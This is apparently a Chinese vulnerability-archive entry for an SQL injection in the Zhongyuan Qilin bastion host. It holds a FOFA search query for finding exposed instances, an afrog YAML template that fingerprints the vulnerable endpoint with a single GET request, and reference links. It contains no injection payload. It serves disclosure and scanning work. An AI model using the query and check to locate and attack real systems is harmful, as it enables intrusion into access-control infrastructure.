---
title: 'secvpn-admin-commonuser-sqli: 中远麒麟堡垒机 SQL 注入'
cve: ''
severity: 高危
type: ''
vendor: ''
product: secvpn admin commonuser中远麒麟堡垒机
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/secvpn-admin-commonuser-sqli.yaml
biupoc_url: https://poc.biu.life/ti/_xpBA8GPgJGS8nkKtUA4iI_U_8P4rm-YOp6Stiu--FQV7Butm229VSDbr0ZKKO9tvFtvET1Em5GHGBZkMegxkopiGup17O7WrSSVbGeCI37XR5ljP2Rhahg
references:
- https://github.com/ibaiw/2023Hvv/blob/main/%E4%B8%AD%E8%BF%9C%E9%BA%92%E9%BA%9F%E5%A0%A1%E5%9E%92%E6%9C%BASQL%E6%B3%A8%E5%85%A5.md
- https://avd.aliyun.com/detail?id=AVD-2024-1713131
- http://www.sxxdckj.com/cms/a/bei-jing-zhong-yuan-qi-lin-ke-ji-you-xian-gong-si-qi-lin-bao-lei-ji-cun-zai-SQL-zhu-ru-lou-dong-CNVD-2022-86537.html
- https://qvq.im/post/tosec-audit-sqli-to-webshell/
- https://www.ddpoc.com/DVB-2023-4934.html
- https://download.csdn.net/blog/column/10895103/132852400
---

# secvpn-admin-commonuser-sqli: 中远麒麟堡垒机 SQL 注入

> 数据来源：[BiuPoC](https://poc.biu.life/ti/_xpBA8GPgJGS8nkKtUA4iI_U_8P4rm-YOp6Stiu--FQV7Butm229VSDbr0ZKKO9tvFtvET1Em5GHGBZkMegxkopiGup17O7WrSSVbGeCI37XR5ljP2Rhahg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：secvpn admin commonuser中远麒麟堡垒机
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

中远麒麟堡垒机能够提供细粒度的访问控制,最大限度保护用户资源的安全。麒麟堡垒机存在SQL注入漏洞漏洞FOFA: body="url=\"admin.php?controller=admin_index&action=get_user_login_fristauth&username="

## PoC

```yaml
id: secvpn-admin-commonuser-sqli

info:
  name: 中远麒麟堡垒机 SQL 注入
  author: zan8in
  severity: high
  verified: true
  description: |-
    中远麒麟堡垒机能够提供细粒度的访问控制,最大限度保护用户资源的安全。麒麟堡垒机存在SQL注入漏洞漏洞
    FOFA: body="url=\"admin.php?controller=admin_index&action=get_user_login_fristauth&username="
  reference:
    - https://mp.weixin.qq.com/s/lQZFyP2BmFvDdtmIPz08uw
  tags: secvpn,sqli
  created: 2023/09/06

rules:
  r0:
    request:
      method: GET
      path: /admin.php?controller=admin_commonuser
    expression: response.status == 200 && response.body.bcontains(b'"result":0') && response.body.bcontains(b'"msg":"username and password does not match!"')
expression: r0()
```

独立文件：[`pocs/2025/2025_secvpn-admin-commonuser-sqli-中远麒麟堡垒机-sql-注入.yaml`](../../pocs/2025/2025_secvpn-admin-commonuser-sqli-中远麒麟堡垒机-sql-注入.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/secvpn-admin-commonuser-sqli.yaml
- https://github.com/ibaiw/2023Hvv/blob/main/%E4%B8%AD%E8%BF%9C%E9%BA%92%E9%BA%9F%E5%A0%A1%E5%9E%92%E6%9C%BASQL%E6%B3%A8%E5%85%A5.md
- https://avd.aliyun.com/detail?id=AVD-2024-1713131
- http://www.sxxdckj.com/cms/a/bei-jing-zhong-yuan-qi-lin-ke-ji-you-xian-gong-si-qi-lin-bao-lei-ji-cun-zai-SQL-zhu-ru-lou-dong-CNVD-2022-86537.html
- https://qvq.im/post/tosec-audit-sqli-to-webshell/
- https://www.ddpoc.com/DVB-2023-4934.html
- https://download.csdn.net/blog/column/10895103/132852400
